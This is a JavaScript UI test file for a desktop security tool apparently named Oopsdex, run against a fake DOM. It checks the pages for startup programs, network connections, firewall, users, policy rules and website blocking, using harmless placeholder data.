// Tests of the pages without a window: "node --test internal/page/". The document here is only as good
// as the scripts of the pages need it. What the pages look like, somebody has to see in the app.
"use strict";

const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const test = require("node:test");
const vm = require("node:vm");

class Element {
  constructor(tag) {
    Object.assign(this, { tag, children: [], parent: null, hidden: false, className: "", id: "", style: {}, title: "", open: false, scrollTop: 0, clientWidth: 1000, clientHeight: 0, offsetTop: 0, offsetHeight: 20, values: {}, dataset: {}, value: "" });
    this.tabIndex = ["button", "input", "summary"].includes(tag) ? 0 : -1;
  }
  setAttribute(name, value) { this.values[name] = value; if (name === "class") this.className = value; }
  getAttribute(name) { return name in this.values ? this.values[name] : null; }
  removeAttribute(name) { delete this.values[name]; }
  scrollIntoView() {}
  put(c) { if (c instanceof Element) c.parent = this; return c; }
  append(...all) { this.children.push(...all.map((c) => this.put(c instanceof Element ? c : String(c)))); }
  prepend(...all) { this.children.unshift(...all.map((c) => this.put(c))); }
  replaceChildren(...all) { for (const c of this.children) if (c instanceof Element) c.parent = null; this.children = []; this.append(...all); }
  get textContent() { return this.children.map((c) => (c instanceof Element ? c.textContent : c)).join(""); }
  set textContent(text) { this.replaceChildren(String(text)); }
  get all() { return this.children.flatMap((c) => (c instanceof Element ? [c, ...c.all] : [])); }
  get parentElement() { return this.parent; }
  get classList() { return { toggle: (name, on) => (this.className = [...this.className.split(" ").filter((c) => c && c !== name), ...(on ? [name] : [])].join(" ")) }; }
  // Only what the scripts use: "ul", "#id .class", "tr.on" and "button, input".
  querySelectorAll(what) {
    const is = (e, one) => one.match(/[#.]?[\w-]+/g).every((s) => (s[0] === "#" ? e.id === s.slice(1) : s[0] === "." ? e.className.split(" ").includes(s.slice(1)) : e.tag === s));
    const found = what.split(", ").flatMap((w) => w.split(" ").reduce((from, one) => from.flatMap((e) => e.all.filter((c) => is(c, one))), [this]));
    return this.all.filter((e) => found.includes(e)); // in the order of the page
  }
  get firstElementChild() { return this.children.find((c) => c instanceof Element) || null; }
  querySelector(what) { return this.querySelectorAll(what)[0] || null; }
  contains(e) { return e === this || this.all.includes(e); }
  checkVisibility() { for (let e = this; e; e = e.parent) if (e.hidden || (e.tag === "dialog" && !e.open)) return false; return true; }
  showModal() { this.open = true; }
  close() { this.open = false; }
  focus() { this.document.activeElement = this; }
}

// page opens index.html and its code. Go answers with what is in views, and p.asked is what it is asked.
// search is the answer to a search on the page Malware, and p.gives has the ones for the other pages.
function page(view, search = () => null) {
  const html = fs.readFileSync(path.join(__dirname, "static/index.html"), "utf8");
  const root = new Element("root"), ids = {};
  let at = root;
  for (const [, end, tag, values, text] of html.matchAll(/<!--[^]*?-->|<(\/?)([a-z0-9]+)([^>]*)>|([^<]+)/g)) {
    if (!tag && !text) continue; // a comment
    if (text) { if (text.trim()) at.append(text.trim()); continue; }
    if (end) { at = at.parent; continue; }
    const e = new Element(tag);
    for (const [, name, value = ""] of values.matchAll(/([a-z-]+)(?:="([^"]*)")?/g)) {
      if (name === "id") ids[(e.id = value)] = e;
      if (name === "class") e.className = value;
      if (name === "hidden") e.hidden = true;
      if (name === "tabindex") e.tabIndex = Number(value);
      if (name.startsWith("aria-")) e.values[name] = value;
    }
    at.append(e);
    if (!["meta", "link", "img", "input", "path", "rect", "circle"].includes(tag)) at = e;
  }
  const p = { asked: [], searched: [], pasted: [], answers: {}, gives: { oopsie: () => ({ lines: [] }), history: () => history(), scan: () => scanned({ state: "ready", mark: "", when: "" }), code: () => checked({ state: "ready", title: "Check a project" }), rules: () => ruled(), users: () => people(), firewall: () => fires(), errors: () => lookedUp({ state: "ready" }), secrets: () => ({ state: "ready", title: "", says: "", text: "", more: false }), packages: () => bought({ state: "ready", title: "Check your packages" }), requests: () => choosing() }, now: 5000, view, fails: null, $: (id) => ids[id] };
  const document = {
    body: root.querySelector("body"), getElementById: (id) => ids[id] || root.all.find((e) => e.id === id) || null, createElement: (tag) => new Element(tag), createElementNS: (_, tag) => new Element(tag),
    querySelector: (what) => root.querySelector(what), querySelectorAll: (what) => root.querySelectorAll(what), addEventListener() {}, hidden: false,
    documentElement: root.querySelector("html"),
  };
  document.activeElement = document.body;
  Element.prototype.document = document;
  p.document = document;
  p.listen = {};
  const answer = (ok, data) => ({ ok, json: async () => JSON.parse(JSON.stringify(data)) });
  const fetch = async (address, how) => {
    if (address === "/api/view") return answer(true, p.view);
    if (address.startsWith("/api/malware?")) {
      const asked = Object.fromEntries(new URLSearchParams(address.split("?")[1]));
      p.searched.push(asked);
      return p.fails ? answer(false, p.fails) : answer(true, await search(asked));
    }
    const [name, about] = address.replace("/api/", "").split("?");
    if (how && how.body !== undefined) { // somebody pasted a text
      p.pasted.push([about ? name + "?" + about : name, how.body]);
      return p.fails ? answer(false, p.fails) : answer(true, p.answers[name]());
    }
    if (name === "names" && !how) return answer(true, { names: p.names || {} });
    if (p.gives[name] && !how) {
      const found = p.gives[name](Object.fromEntries(new URLSearchParams(about)));
      return answer(!found.says || !!found.title, found); // a problem has no title
    }
    p.asked.push(address.replace("/api/", ""));
    return p.fails ? answer(false, p.fails) : answer(true, null);
  };
  const context = vm.createContext({
    document, fetch, URLSearchParams, performance: { now: () => p.now }, addEventListener: (name, f) => (p.listen[name] = f), scrollTo() {}, Node: { DOCUMENT_POSITION_PRECEDING: 2 },
    setInterval() {}, clearTimeout() {}, setTimeout: (f) => (p.later = f), // a test calls p.later when the time is over
  });
  for (const [, file] of html.matchAll(/<script src="([a-z]+\.js)" defer>/g)) vm.runInContext(fs.readFileSync(path.join(__dirname, "static", file), "utf8"), context);
  vm.runInContext("pause = async () => {}", context); // Oopsie thinks for a moment, and a test doesn't
  p.listen.DOMContentLoaded();
  p.open = async (id) => { vm.runInContext("openGuide", context)(id); await p.settle(); };
  p.settle = () => new Promise((done) => setTimeout(done, 5));
  p.show = async (next) => { p.view = next; p.$("closing").oncancel(); await p.settle(); p.asked.pop(); }; // any question brings the new view
  p.click = async (text, where) => { p.now += 2000; p.button(text, where).onclick(); await p.settle(); };
  p.to = async (...ids) => { for (const id of ids) { p.$(id).onclick(); await p.settle(); } p.now += 2000; };
  p.rows = (id) => p.$(id + "-table").querySelector("tbody").querySelectorAll("tr").map((r) => r.querySelectorAll("td").map((c) => c.textContent).join(" | "));
  p.signs = (id) => p.$(id + "-table").querySelector("tbody").querySelectorAll("svg").map((m) => m.className);
  p.row = (id, n) => p.$(id + "-table").querySelector("tbody").querySelectorAll("tr")[n];
  p.press = (id, key) => p.$(id).onkeydown({ key, preventDefault() {} });
  p.button = (text, where = document.body) => where.querySelectorAll("button").find((b) => b.textContent === text && b.checkVisibility());
  return p;
}

const choosing = (more) => ({ state: "choose", apps: [], hidden: "", name: "", port: 0, address: "", rows: [], leftOut: 0, most: 0, folder: "", ai: { on: false, says: "" }, ...more });
const listens = (rows, more) => choosing({ state: "live", name: "shop", port: 8000, address: "http://localhost:18000", rows, most: 200, ...more });
const sent = (id, more) => ({ id, method: "GET", url: "/page/" + id, status: 200, means: "OK", took: "12 ms", time: "14:02:07", done: true, failed: false, slow: false, found: false, ...more });
const side = (more) => ({ kind: "", body: "", note: "Nothing.", size: "", headers: [], secrets: [], ...more });
const whole = (row, more) => ({ ...row, title: "", text: "", known: "", gaps: "", sent: side(), came: side(), log: { state: "off", says: "Choose it once.", notes: [], files: [] }, ...more });
const bought = (more) => ({ state: "done", title: "A title", text: "", mark: "", who: "OSV.dev", count: 0, notes: [], sends: [], more: 0, packages: [], ...more });
const lookedUp = (more) => ({ state: "done", title: "Oopsdex knows this error", text: "", findings: [], others: [], similar: [], ...more });
const update = (more) => ({ release: true, on: true, looked: true, failed: false, state: "", version: "", how: "install", percent: 0, says: "You have the newest version, 1.2.3.", ...more });
const views = (more) => ({
  top: "text", title: "Oopsdex is watching", text: "It looked.", note: "", first: false, tea: false, closing: false, startup: false, stopped: false, until: "", tray: true, items: [], news: [], extensions: [], browsers: [], browsersLooked: true, hosts: [], editors: [], starts: [],
  programs: [], noProgram: "No program has an open connection.", hidden: "", unseen: [], onlyWarnings: false, weekly: false, scanWeekly: false, downloads: true, looksCopied: "", copied: { has: false, found: null, said: "" }, hacked: { what: "", guide: "", step: 0, steps: 0, left: [] }, look: "", colors: "", version: "1.2.3", lookedAt: "14:02", unread: [], known: [], starting: { mark: "ok", text: "14 programs start by themselves, nothing new" }, protection: { looked: true, looking: false, about: "All of this is on.", checks: [] }, scan: summary(), code: { asks: "", project: "", running: false }, update: update(), control: control(), ...more,
});
const control = (more) => ({ has: true, rules: 0, fire: 0, busy: "", said: "", ...more }); // only Windows has these pages
const summary = (more) => ({ running: false, now: "", last: "The last scan was today at 14:10, and found nothing.", when: "today at 14:10", files: 207, tab: "", count: 0, first: null, downloads: { mark: "ok", text: "Each new program and archive is checked" }, disks: [], ...more });
const item = (id, name, more) => ({ id, name, says: "starts by itself with the computer", short: "in an unusual folder", why: "Why `" + name + "`.", do: "Do this:\n\n1. One\n2. Two", also: [], command: "/tmp/" + name, from: "a file", folder: true, gone: false, ...more });
const online = (id, name, more) => item(id, name, { says: "talked to 203.0.113.0", from: "", ...more }); // nothing starts it, so it is on the page Connections
const program = (name, count, more) => ({ name, file: "/opt/" + name, folder: "/opt", item: 0, short: "", addresses: Array.from({ length: count }, (_, n) => ({ address: "203.0.113." + n, port: 443, times: 1, near: false })), ...more });
const start = (name, more) => ({ name, from: "HKCU\\Run", command: "/opt/" + name, signed: "yes", item: 0, new: "", ...more });
const visible = (p) => p.document.querySelectorAll("main").filter((m) => !m.hidden).map((m) => m.id);

async function opened(view, ...ids) {
  const p = page(view, () => found([]));
  await p.settle();
  await p.to(...ids);
  return p;
}

test("a double click is an answer about one program only", async () => {
  const p = await opened(views({ top: "item", items: [item(1, "alpha"), item(2, "beta")] }), "to-starts");
  const know = p.button("I know this program");
  know.onclick();
  p.view = views({ top: "answer", title: "Oopsdex won't show alpha again", text: "It comes back.", items: [item(2, "beta")], known: [{ id: 1, name: "alpha", note: "" }] });
  know.onclick(); // before the page has changed
  await p.settle();
  p.now += 200;
  p.button("I know this program").onclick(); // the one of beta, which came to its place
  p.button("Undo").onclick();
  p.button("Show the next one").onclick();
  await p.settle();
  assert.deepEqual(p.asked, ["know?id=1"]);
  assert.match(p.$("starts-answer").textContent, /^Oopsdex won't show alpha again\. It comes back\. 1 more thing needs you\.UndoShow the next one$/);
  await p.click("Undo");
  assert.deepEqual(p.asked, ["know?id=1", "undo"]);
  await p.to("to-history", "tab-known");
  assert.deepEqual(p.rows("history"), ["Fine: alpha | A program"]);
});

test("a row that comes to the top by itself can't get the click for the one before", async () => {
  const p = await opened(views({ top: "item", items: [item(1, "alpha"), item(2, "beta")] }), "to-starts");
  await p.show(views({ top: "item", items: [item(2, "beta")] })); // alpha isn't there any more
  p.button("I know this program").onclick();
  await p.settle();
  assert.deepEqual(p.asked, []);
  await p.click("I know this program");
  assert.deepEqual(p.asked, ["know?id=2"]);
});

test("the page with the connections has the same answer in the same place", async () => {
  const p = await opened(views({ top: "item", items: [online(1, "alpha")], programs: [program("alpha", 1, { item: 1 })], noProgram: "" }), "to-net");
  assert.match(p.$("net-details").textContent, /^alphaalpha talked to 203\.0\.113\.0\. Why alpha\./);
  p.view = views({ top: "answer", title: "Oopsdex won't show alpha again", text: "It comes back." });
  await p.click("I know this program");
  assert.match(p.$("net-answer").textContent, /^Oopsdex won't show alpha again.*Nothing else needs you right now\.UndoOK$/);
});

test("it says that it can't see everything, in the table and on the map", async () => {
  const hidden = "Your computer talks to 2 addresses, but Oopsdex can't see which programs do that.";
  const p = await opened(views({ noProgram: "", hidden, unseen: ["a", "b"] }), "to-net");
  assert.equal(p.$("net-lead").textContent, hidden);
  assert.equal(p.$("net-empty").textContent, hidden);
  await p.to("tab-map");
  assert.equal(p.$("map").textContent, hidden);
  assert.doesNotMatch(p.$("net").textContent, /No program/);
  await p.show(views({ noProgram: "", hidden, unseen: ["a", "b"], programs: [program("chat", 1)] }));
  assert.ok(p.$("unseen").textContent.startsWith(hidden));
  assert.ok(p.$("unseen").textContent.includes("Show the details (2)"));
});

test("a program is next to its own addresses", async () => {
  const p = await opened(views({ programs: [program("many", 60), program("one", 1)], noProgram: "" }), "to-net");
  assert.deepEqual(p.rows("net"), ["many | 203.0.113.0 and 59 more | No warning sign | 60", "one | 203.0.113.0 | No warning sign | 1"]);
  await p.to("tab-map");
  const place = (look) => p.$("map").children.filter((e) => e.className === look).map((e) => parseFloat(e.style.top));
  let [many, one] = place("program"), addresses = place("address");
  assert.equal(addresses.length, 6); // 4 of them, the button, and the one of the other program
  assert.equal(many, addresses[2]);
  assert.equal(one, addresses[5]);
  p.button("56 more addresses").onclick();
  [many, one] = place("program"), addresses = place("address");
  assert.equal(addresses.length, 62);
  assert.equal(many, addresses[2]); // near its start, where somebody sees it
  assert.equal(one, addresses[61]);
  assert.ok(addresses.every((y, n) => !n || y - addresses[n - 1] >= 30), "they are on top of each other");
  assert.ok(parseFloat(p.$("map").style.height) > addresses[61]);
  p.button("Show less").onclick();
  assert.equal(place("address").length, 6);
});

test("an error is a sentence above all pages, until somebody has read it", async () => {
  const p = await opened(views({ top: "item", items: [item(1, "alpha")] }), "to-starts");
  p.fails = { says: "Oopsdex couldn't save this.", detail: "open guard.json: read-only file system" };
  p.button("I know this program").onclick();
  await p.settle();
  assert.equal(p.$("problem").checkVisibility(), true);
  assert.equal(p.$("problem").querySelector("p").textContent, "Oopsdex couldn't save this.open guard.json: read-only file system");
  p.$("to-net").onclick();
  assert.equal(p.$("problem").checkVisibility(), true);
  p.$("problem-ok").onclick();
  assert.equal(p.$("problem").hidden, true);
});

test("a problem of the program stays away after OK", async () => {
  const problem = { says: "It couldn't read the list.", detail: "x" };
  const p = page(views({ problem }));
  await p.settle();
  assert.equal(p.$("problem").hidden, false);
  p.$("problem-ok").onclick();
  await p.show(views({ problem, lookedAt: "14:03" }));
  assert.equal(p.$("problem").hidden, true);
  await p.show(views({ problem: { says: "Something else." } }));
  assert.equal(p.$("problem").hidden, false);
});

test("the Tab key stays in the page, and in the open question", async () => {
  const p = await opened(views({ programs: [program("chat", 1)], noProgram: "" }));
  let stopped = 0;
  const tab = (shiftKey) => p.listen.keydown({ key: "Tab", shiftKey, preventDefault: () => stopped++ });
  p.$("oopsie-open").focus(); // the last one
  tab(false);
  assert.ok(p.document.activeElement === p.$("to-home"));
  tab(true);
  assert.ok(p.document.activeElement === p.$("oopsie-open"));
  assert.equal(stopped, 2);
  p.$("protection-again").focus();
  tab(false);
  assert.equal(stopped, 2); // the system does it
  await p.show(views({ closing: true }));
  p.$("closing-stay").focus();
  tab(false);
  assert.equal(p.document.activeElement, p.$("closing-close"));
});

test("the end of a long name stays", async () => {
  const p = await opened(views({ starts: [start("invoice from the company in march.pdf.exe")] }), "to-starts");
  const name = p.row("starts", 0).querySelector("b");
  assert.deepEqual(name.children.map((c) => c.textContent), ["invoice from the company in mar", "ch.pdf.exe"]);
  assert.equal(name.title, "invoice from the company in march.pdf.exe");
});

test("the keys for the size of the text, and for the search", async () => {
  const p = await opened(views());
  for (const key of ["+", "=", "-", "0", "a"]) p.listen.keydown({ key, ctrlKey: true, preventDefault() {} });
  p.listen.keydown({ key: "-", preventDefault() {} });
  assert.deepEqual(p.asked, ["zoom?by=1", "zoom?by=1", "zoom?by=-1", "zoom?by=0"]);
  for (const [page, field] of [["scan", "scan-find"], ["starts", "starts-find"], ["net", "net-find"], ["history", "history-find"], ["code", "code-find"], ["users", "users-find"], ["firewall", "firewall-find"], ["malware", "search"]]) {
    await p.to("to-" + page);
    p.listen.keydown({ key: "f", ctrlKey: true, preventDefault() {} });
    assert.equal(p.document.activeElement, p.$(field), page);
  }
});

// ---- The menu, and the bar at the bottom ----

test("the menu opens one page, and the keyboard goes to its heading", async () => {
  const p = await opened(views());
  assert.deepEqual(visible(p), ["home"]);
  const buttons = p.$("menu").querySelectorAll("button").filter((b) => b.id !== "to-oopsie"); // that one opens a window over the page
  const others = ["to-guide", "to-first", "to-tea", "to-remove", "to-hacked", "to-scam", "to-checkup", "to-path"]; // these open in another way
  assert.deepEqual(buttons.map((b) => b.id).sort(), p.document.querySelectorAll("main").map((m) => "to-" + m.id).filter((id) => !others.includes(id)).sort());
  for (const b of [...buttons.slice(1), buttons[0]]) {
    b.onclick();
    await p.settle();
    const name = b.id.slice(3);
    assert.deepEqual(visible(p), [name]);
    assert.equal(p.document.activeElement, p.document.querySelector("#" + name + " h1"), name);
    assert.deepEqual(buttons.filter((o) => o.values["aria-current"] === "page"), [b]);
    assert.ok(b.values.title === undefined || b.values.title); // in a narrow window, only the picture is there
  }
});

test("every page has one yellow button at most above its lists", async () => {
  for (const view of [views({ first: true }), views({ top: "item", items: [item(1, "alpha"), item(2, "beta")], update: update({ state: "new", version: "2.0.0" }) }), views({ top: "answer", items: [item(2, "beta")] }), views({ stopped: true, update: update({ state: "new", version: "2.0.0" }) })]) {
    const p = await opened(view);
    for (const b of p.$("menu").querySelectorAll("button")) {
      await p.to(b.id);
      const yellow = p.$(b.id.slice(3)).querySelectorAll(".hero .main, .tools .main, .acts .main").filter((b) => b.checkVisibility());
      assert.ok(yellow.length <= 1, b.id + ": " + yellow.map((b) => b.textContent));
    }
  }
});

test("the menu says next to each page how much there is to look at", async () => {
  const p = await opened(views({ top: "item", items: [item(1, "alpha"), online(2, "beta"), online(3, "gamma")], scan: summary({ count: 4, first: malware(7) }) }), "to-settings");
  assert.deepEqual(["scan", "starts", "net"].map((id) => p.$("to-" + id).textContent), ["Scan4to look at", "Starts by itself1to look at", "Connections2to look at"]);
  assert.equal(p.$("count-net").checkVisibility(), true);
  await p.show(views());
  assert.deepEqual(["scan", "starts", "net"].map((id) => p.$("count-" + id).hidden), [true, true, true]);
});

test("the bar at the bottom says what is going on, on every page", async () => {
  const antivirus = (state) => ({ looked: true, looking: false, about: "", checks: [{ id: "antivirus", name: "Microsoft Defender", state, text: state, reason: "", guide: "" }] });
  const p = await opened(views({ protection: antivirus("on") }), "to-malware");
  const says = () => p.$("status").children.filter((e) => e.checkVisibility()).map((e) => e.textContent).filter(Boolean);
  assert.deepEqual(says(), ["Watching", "Pause for 1 hour", "Last scan: today at 14:10, 207 files", "Microsoft Defender: on", "Sends nothing about you", "Ask Oopsie"]);
  await p.click("Pause for 1 hour");
  await p.show(views({ stopped: true, until: "15:00", tray: false, protection: antivirus("unknown"), scan: summary({ running: true, now: "Looking at your downloads" }) }));
  assert.deepEqual(says(), ["Paused until 15:00", "Watch again", "Looking at your downloads", "Microsoft Defender: nobody knows", "Quit Oopsdex", "Sends nothing about you", "Ask Oopsie"]);
  await p.click("Watch again");
  await p.click("Quit Oopsdex");
  assert.deepEqual(p.asked, ["stop", "start", "quit"]);
  await p.show(views({ scan: summary({ when: "", files: 0 }) }));
  assert.deepEqual(says(), ["Watching", "Pause for 1 hour", "No scan yet", "Sends nothing about you", "Ask Oopsie"]); // and never "on" for what nobody asked
});

test("Look on Home goes to the program on its own page", async () => {
  const p = await opened(views({ top: "item", title: "Look at these 2 programs", items: [item(1, "alpha"), online(2, "beta")], programs: [program("other", 1), program("beta", 1, { item: 2 })], noProgram: "" }));
  assert.match(p.$("more").textContent, /^Also look atbetain an unusual folderLook$/);
  await p.click("Look", p.$("more"));
  assert.deepEqual(visible(p), ["net"]);
  assert.match(p.$("net-details").textContent, /^betabeta talked/);
  p.now += 2000;
  await p.to("to-home");
  await p.click("See the details");
  assert.deepEqual(visible(p), ["starts"]);
  assert.match(p.$("starts-details").textContent, /^alphaalpha starts by itself/);
  assert.equal(p.document.activeElement, p.$("starts-title"));
});

// ---- Rules, Users and Firewall ----

const ruleLine = (id, value, options, more) => ({ id, name: "Line " + id, about: "About " + id, mark: "ok", value, options: options.map(([value, text]) => ({ value, text })), fixed: "", undo: "", ...more });
const ruled = (more) => ({
  locked: "", level: "normal", others: [{ id: 7, name: "Office" }], back: "To be one again, open Users.", path: null, maker: "Nobody knows Oopsdex.",
  lines: [ruleLine("asks", "5", [["5", "Ask yes or no"], ["1", "Ask for the password"]]), ruleLine("path", "off", [["off", "Do nothing"], ["on", "Tell me"]]), ruleLine("lock", "0", [["0", "Do nothing"], ["300", "5 minutes"], ["600", "10 minutes"]]), ruleLine("tries", "now", [["now", "3 tries"], ["0", "Do nothing"], ["10", "10 tries"]]), ruleLine("remote", "1", [["0", "Allow"], ["1", "Block"]], { fixed: "Windows Home has none." })],
  ...more,
});
const person = (id, name, more) => ({ id, name, account: "", mark: "ok", can: "Normal programs", password: "Not known", last: "Never", title: name + " is a normal user", says: "Says.", actions: [], why: "", ...more });
const people = (more) => ({ locked: "", users: [person(1, "Sara", { why: "You can't take away your own rights here." }), person(2, "Ali", { actions: ["password", "administrator", "off"] })], ...more });
const fires = (more) => ({
  locked: "", mark: "ok", title: "The firewall of Windows is on", says: "Says.", off: false, since: "09:12",
  programs: [{ id: 3, name: "old.exe", file: "C:\\Games\\old.exe", mark: "", out: "Allowed", in: "Blocked", seen: 1, says: "No rule.", actions: ["block", "home"] }],
  rules: [{ program: "old.exe", file: "C:\\Games\\old.exe", side: "Out", does: "Blocks", where: "Everywhere", mine: true, name: "Oopsdex blocks old.exe (out)" }],
  networks: [{ name: "At home", mark: "ok", does: "On", in: "Only programs with a rule", now: true }], sites: [], noSites: "", ...more,
});
const rule = (p, id) => p.document.getElementById("rule-" + id);
const change = (p, id, value) => { rule(p, id).value = value; rule(p, id).onchange(); };

test("from a connection, one click leads to the program in the firewall", async () => {
  const p = await opened(views({ programs: [program("old.exe", 1, { file: "C:\\Games\\old.exe" }), program("old.exe", 1, { file: "Z:\\old.exe" })] }));
  const one = fires().programs[0], chat = { ...one, id: 9, name: "chat.exe", file: "C:\\chat.exe" };
  p.gives.firewall = () => fires({ programs: [chat, { ...one, file: "c:\\games\\OLD.exe" }] });
  await p.to("to-firewall");
  p.row("firewall", 0).onclick(); // they looked at chat.exe before
  assert.match(p.$("firewall-details").textContent, /^chat\.exe/);
  await p.to("to-net");
  p.row("net", 0).onclick();
  p.now += 2000;
  p.button("Show it in the firewall").onclick();
  assert.deepEqual(visible(p), ["firewall"]);
  assert.equal(p.$("firewall-details").hidden, true); // the answer isn't there, and chat.exe isn't what they want
  await p.settle();
  assert.match(p.$("firewall-details").textContent, /^old\.exe/);
  p.button("Block it").onclick(); // this click began before they could read it
  await p.settle();
  assert.deepEqual(p.asked, []);
  // Another program with the same name, which the firewall doesn't know: nothing is chosen.
  await p.to("to-net");
  p.row("net", 1).onclick();
  await p.click("Show it in the firewall");
  assert.equal(p.$("firewall-details").hidden, true);
  assert.equal(p.$("firewall-find").value, "old.exe");
  assert.equal(p.rows("firewall").length, 1);
  await p.to("to-net");
  await p.show(views({ programs: [program("old.exe", 1)], control: control({ has: false }) }));
  p.row("net", 0).onclick();
  assert.equal(p.button("Show it in the firewall"), undefined);
});

test("only Windows has the pages Firewall, Users and Rules", async () => {
  const p = await opened(views({ control: control({ has: false }) }));
  for (const id of ["control", "to-firewall", "to-users", "to-rules"]) assert.equal(p.$(id).hidden, true, id);
  await p.show(views());
  for (const id of ["control", "to-firewall", "to-users", "to-rules"]) assert.equal(p.$(id).hidden, false, id);
});

test("a rule only changes with Save, and only the changes go out", async () => {
  const p = await opened(views(), "to-rules");
  assert.equal(p.$("rules-acts").hidden, true);
  change(p, "lock", "600");
  assert.equal(p.$("rules-save").textContent, "Save 1 change");
  assert.match(p.$("rules-note").textContent, /^Windows asks if Oopsdex may do this\. Nobody knows Oopsdex\.$/);
  assert.match(p.$("rules-details").textContent, /^Line lockAbout lock/);
  const open = rule(p, "path");
  open.onfocus();
  assert.match(p.$("rules-details").textContent, /^Line pathAbout path/);
  assert.equal(rule(p, "path"), open, "a list of answers that is open would close");
  change(p, "lock", "0"); // like it was
  assert.equal(p.$("rules-acts").hidden, true);
  change(p, "path", "on");
  assert.equal(p.$("rules-note").textContent, "", "nobody needs rights for that");
  change(p, "asks", "1");
  assert.match(p.$("rules-note").textContent, /^Windows asks two times/);
  p.$("rules-cancel").onclick();
  assert.equal(rule(p, "asks").value, "5");
  assert.deepEqual(p.asked, []);
  change(p, "asks", "1");
  await p.to("rules-save");
  assert.deepEqual(p.asked, ["rules/save?asks=1"]);
});

test("a level chooses several lines, and leaves what somebody has chosen already", async () => {
  const p = await opened(views(), "to-rules");
  p.$("level-strict").onchange();
  assert.equal(p.$("level-strict").checked, true);
  await p.to("rules-save");
  assert.deepEqual(p.asked, ["rules/save?asks=1&path=on&lock=600"]); // tries has a limit of its own, and nobody can change remote
  p.gives.rules = () => ruled({ level: "strict", lines: ruled().lines.map((l) => (l.id === "asks" ? { ...l, value: "1", undo: "Ask yes or no" } : l)) });
  await p.show(views({ control: control({ said: "Saved." }) }));
  assert.equal(p.$("level-strict").checked, true);
  assert.match(p.$("rules-said").textContent, /^Saved\.OK$/);
  await p.click("Undo", p.$("rules-details"));
  assert.equal(p.asked.at(-1), "rules/undo?line=asks");
});

test("Locked explains everything before, and needs another administrator", async () => {
  const p = await opened(views(), "to-rules");
  p.$("level-locked").onchange();
  assert.equal(p.$("lock").open, true);
  assert.equal(p.$("level-locked").checked, false);
  assert.match(p.$("lock").textContent, /Office.*Windows asks for a password.*To be one again/);
  p.$("lock-no").onclick();
  assert.deepEqual(p.asked, []);
  p.$("level-locked").onchange();
  p.$("lock-other").value = "7";
  await p.to("lock-yes");
  assert.deepEqual(p.asked, ["rules/lock?by=7"]);
  p.gives.rules = () => ruled({ others: [] });
  await p.show(views());
  p.$("level-locked").onchange();
  assert.equal(p.$("lock-yes").hidden, true);
  await p.to("lock-users");
  assert.deepEqual(visible(p), ["users"]);
  p.gives.rules = () => ruled({ level: "locked" });
  await p.to("to-rules");
  assert.deepEqual(["normal", "strict", "locked"].map((l) => p.$("level-" + l).disabled), [true, true, false]);
  assert.equal(p.$("level-back").checkVisibility(), true);
});

test("while Windows asks, nobody can change something else", async () => {
  const p = await opened(views({ control: control({ busy: "Windows asks." }) }), "to-rules");
  assert.equal(p.$("rules-said").textContent, "Windows asks.");
  assert.ok(p.$("rules-lines").querySelectorAll("select").every((s) => s.disabled));
  await p.to("to-users");
  p.row("users", 1).onclick();
  assert.equal(p.$("users-details").querySelectorAll("button").length, 0);
  await p.to("to-firewall");
  p.row("firewall", 0).onclick();
  assert.equal(p.$("firewall-details").querySelectorAll("button").length, 0);
  assert.equal(p.$("firewall-choose").hidden, true);
});

test("a new PATH is on Home and in the menu, and the old one can come back", async () => {
  const p = await opened(views({ control: control({ rules: 1 }) }));
  assert.match(p.$("more").textContent, /Your PATHchangedLook/);
  p.gives.rules = () => ruled({ path: { added: ["C:\\Evil"], gone: [], reordered: false } });
  await p.click("Look", p.$("more"));
  assert.deepEqual(visible(p), ["rules"]);
  assert.match(p.$("rules-details").textContent, /^Your PATH changedNewC:\\Evil/);
  await p.click("Bring the old one back");
  await p.click("Keep the new one");
  assert.deepEqual(p.asked, ["path/back", "path/keep"]);
});

test("nobody can choose a program to block while another firewall decides", async () => {
  const p = await opened(views(), "to-firewall");
  assert.equal(p.$("firewall-choose").hidden, false);
  p.gives.firewall = () => fires({ other: true });
  await p.to("to-users");
  await p.to("to-firewall");
  assert.equal(p.$("firewall-choose").hidden, true);
});

test("a user only gets the buttons that are possible, and what takes something away asks first", async () => {
  const p = await opened(views(), "to-users");
  assert.deepEqual(p.rows("users"), ["Fine: Sara | Normal programs | Not known | Never", "Fine: Ali | Normal programs | Not known | Never"]);
  assert.match(p.$("users-details").textContent, /You can't take away your own rights here\.$/);
  p.row("users", 1).onclick();
  await p.click("Set a password");
  await p.click("Turn off");
  assert.equal(p.$("sure").open, true);
  assert.deepEqual(p.asked, ["users/password?id=2"]);
  p.now += 1000;
  await p.to("sure-yes");
  await p.to("users-add");
  assert.deepEqual(p.asked, ["users/password?id=2", "users/set?id=2&to=off", "users/add"]);
});

const siteOf = (site, more) => ({ site, mark: "ok", does: "Blocked", names: [site, "www." + site], says: "Nobody finds it.", again: false, ...more });

test("somebody blocks a website for everybody, and allows it again", async () => {
  const p = await opened(views(), "to-firewall"), field = p.$("firewall-site");
  assert.equal(field.hidden, true); // only on its own tab
  await p.to("tab-sites");
  assert.deepEqual([field.hidden, p.$("firewall-block").hidden, p.$("firewall-choose").hidden], [false, false, true]);
  assert.match(p.$("firewall-state").textContent, /^Block a website/);
  assert.match(p.$("firewall-empty").textContent, /No website is blocked/);
  field.value = "https://youtube.com/a?b=1&c=2, tiktok.com";
  await p.to("firewall-block");
  assert.deepEqual(p.asked, ["firewall/site?sites=https%3A%2F%2Fyoutube.com%2Fa%3Fb%3D1%26c%3D2%2C%20tiktok.com"]);
  assert.equal(field.value, "");

  p.gives.firewall = () => fires({ sites: [siteOf("tiktok.com", { mark: "bad", does: "Only a part", again: true }), siteOf("youtube.com")] });
  await p.to("tab-allowed");
  await p.to("tab-sites");
  await p.to("to-firewall");
  assert.deepEqual(p.rows("firewall"), ["Look at it: tiktok.com | Only a part | Everybody | 2 names", "Fine: youtube.com | Blocked | Everybody | 2 names"]);
  assert.match(p.$("firewall-state").textContent, /^2 websites are blocked/);
  p.row("firewall", 1).onclick();
  assert.equal(p.button("Block it again"), undefined);
  await p.click("Allow it again");
  p.row("firewall", 0).onclick();
  await p.click("Block it again");
  assert.deepEqual(p.asked.slice(1), ["firewall/open?site=youtube.com", "firewall/site?sites=tiktok.com"]);

  // On the computer of a company, somebody only sees them.
  p.gives.firewall = () => fires({ sites: [siteOf("youtube.com")], noSites: "You can't change this here." });
  await p.to("to-firewall");
  p.row("firewall", 0).onclick();
  assert.equal(p.$("firewall-details").querySelectorAll("button").length, 0);
